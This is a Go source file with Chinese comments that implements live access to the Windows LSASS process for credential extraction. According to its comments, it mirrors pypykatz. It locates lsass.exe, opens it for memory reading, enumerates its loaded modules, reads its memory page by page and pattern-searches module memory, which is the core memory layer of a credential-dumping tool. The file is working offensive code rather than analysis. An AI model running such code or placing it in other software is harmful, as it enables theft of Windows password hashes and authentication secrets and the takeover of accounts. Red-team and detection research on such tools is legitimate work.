//go:build windows

// Windows live 模式：直接读取运行中的 LSASS 进程内存提取凭证。
//
// 对齐 pypykatz 的 LiveReader：CreateToolhelp32Snapshot 定位 lsass.exe →
// OpenProcess(PROCESS_QUERY_INFORMATION|PROCESS_VM_READ) →
// EnumProcessModules 枚举模块 → ReadProcessMemory 按虚拟地址读取。
package winhash

import (
	"bytes"
	"encoding/binary"
	"errors"
	"fmt"
	"strings"
	"unsafe"

	"golang.org/x/sys/windows"

	"gyhost/internal/i18n"
	"gyhost/internal/mdmp"
)

// liveProc 基于 Windows 进程句柄的内存来源。
type liveProc struct {
	handle  windows.Handle
	modules []mdmp.Module
	build   uint32
	arch    uint16 // 0x9=AMD64, 0x0=INTEL
}

// openLiveLSASS 打开当前系统的 lsass.exe 进程。
func openLiveLSASS() (procMem, error) {
	pid, err := findProcess("lsass.exe")
	if err != nil {
		return nil, err
	}
	h, err := windows.OpenProcess(windows.PROCESS_QUERY_INFORMATION|windows.PROCESS_VM_READ, false, pid)
	if err != nil {
		return nil, fmt.Errorf("%s (pid %d): %w", i18n.T("winhash.err.live_open"), pid, err)
	}
	p := &liveProc{handle: h}
	if err := p.enumerateModules(); err != nil {
		p.close()
		return nil, err
	}
	// 系统版本与架构
	osInfo := windows.RtlGetVersion()
	if osInfo != nil {
		p.build = osInfo.BuildNumber
	}
	var isWow64 bool
	if err := windows.IsWow64Process(h, &isWow64); err == nil && !isWow64 {
		p.arch = 0x9 // AMD64
	}
	if p.arch == 0 && len(p.modules) > 0 {
		p.arch = 0x9 // 默认按 x64 处理（现代 Windows 的 lsass 均为 64 位）
	}
	return p, nil
}

// close 关闭进程句柄。
func (p *liveProc) close() {
	if p.handle != 0 {
		windows.CloseHandle(p.handle)
		p.handle = 0
	}
}

// findProcess 在进程列表中按镜像名查找进程 PID。
func findProcess(name string) (uint32, error) {
	snap, err := windows.CreateToolhelp32Snapshot(windows.TH32CS_SNAPPROCESS, 0)
	if err != nil {
		return 0, err
	}
	defer windows.CloseHandle(snap)
	want := strings.ToLower(name)
	var entry windows.ProcessEntry32
	entry.Size = uint32(unsafe.Sizeof(entry))
	for err = windows.Process32First(snap, &entry); err == nil; err = windows.Process32Next(snap, &entry) {
		exe := windows.UTF16ToString(entry.ExeFile[:])
		if strings.ToLower(exe) == want {
			return entry.ProcessID, nil
		}
	}
	return 0, errors.New(i18n.T("winhash.err.live_lsass"))
}

// enumerateModules 枚举进程已加载模块（对齐 minidump 的模块列表）。
func (p *liveProc) enumerateModules() error {
	var needed uint32
	if err := windows.EnumProcessModules(p.handle, nil, 0, &needed); err != nil {
		return err
	}
	if needed == 0 {
		return nil
	}
	mods := make([]windows.Handle, needed/8)
	if err := windows.EnumProcessModules(p.handle, &mods[0], needed, &needed); err != nil {
		return err
	}
	for _, mod := range mods {
		var info windows.ModuleInfo
		if err := windows.GetModuleInformation(p.handle, mod, &info, uint32(unsafe.Sizeof(info))); err != nil {
			continue
		}
		nameBuf := make([]uint16, 512)
		if err := windows.GetModuleBaseName(p.handle, mod, &nameBuf[0], uint32(len(nameBuf))); err != nil {
			continue
		}
		p.modules = append(p.modules, mdmp.Module{
			Name: strings.ToLower(windows.UTF16ToString(nameBuf)),
			Base: uint64(info.BaseOfDll),
			Size: info.SizeOfImage,
		})
	}
	return nil
}

// moduleByName 按名称前缀查找模块。
func (p *liveProc) moduleByName(name string) *mdmp.Module {
	want := strings.ToLower(name)
	for i := range p.modules {
		if strings.Contains(p.modules[i].Name, want) {
			return &p.modules[i]
		}
	}
	return nil
}

// ReadAt 读取虚拟地址 addr 处 length 字节（逐页读取，未提交页返回 false）。
func (p *liveProc) ReadAt(addr uint64, length int) ([]byte, bool) {
	if length <= 0 {
		return nil, false
	}
	buf := make([]byte, length)
	off := 0
	cur := addr
	for off < length {
		// 到页边界为止，避免 ReadProcessMemory 跨未提交页整体失败。
		pageLeft := 4096 - int(cur%4096)
		chunk := pageLeft
		if chunk > length-off {
			chunk = length - off
		}
		var read uintptr
		err := windows.ReadProcessMemory(p.handle,
			uintptr(cur), &buf[off], uintptr(chunk), &read)
		if err != nil || read != uintptr(chunk) {
			return nil, false
		}
		cur += uint64(chunk)
		off += chunk
	}
	return buf, true
}

// ReadUintAt 读取 8 字节小端整数。
func (p *liveProc) ReadUintAt(addr uint64) (uint64, bool) {
	data, ok := p.ReadAt(addr, 8)
	if !ok {
		return 0, false
	}
	return binary.LittleEndian.Uint64(data), true
}

// SearchInModule 在模块内存范围内搜索 pattern。
func (p *liveProc) SearchInModule(name string, pattern []byte) (int64, error) {
	mod := p.moduleByName(name)
	if mod == nil {
		return -1, fmt.Errorf("module %s not found", name)
	}
	if mod.Base == 0 {
		return -1, fmt.Errorf("module %s has invalid base address 0", name)
	}
	data, ok := p.readFull(mod.Base, uint64(mod.Size))
	if !ok {
		return -1, fmt.Errorf("failed to read module %s", name)
	}
	if idx := bytes.Index(data, pattern); idx >= 0 {
		return int64(mod.Base) + int64(idx), nil
	}
	return -1, nil
}

// readFull 读取 addr 起 length 字节的连续区域（逐页，任何一页失败即失败）。
func (p *liveProc) readFull(addr uint64, length uint64) ([]byte, bool) {
	if length > 512<<20 { // 单模块超过 512MB 拒绝（异常模块）
		return nil, false
	}
	return p.ReadAt(addr, int(length))
}

// BuildNumber 返回系统构建号。
func (p *liveProc) BuildNumber() uint32 { return p.build }

// ArchAMD64 报告进程是否为 x64。
func (p *liveProc) ArchAMD64() bool { return p.arch == 0x9 }
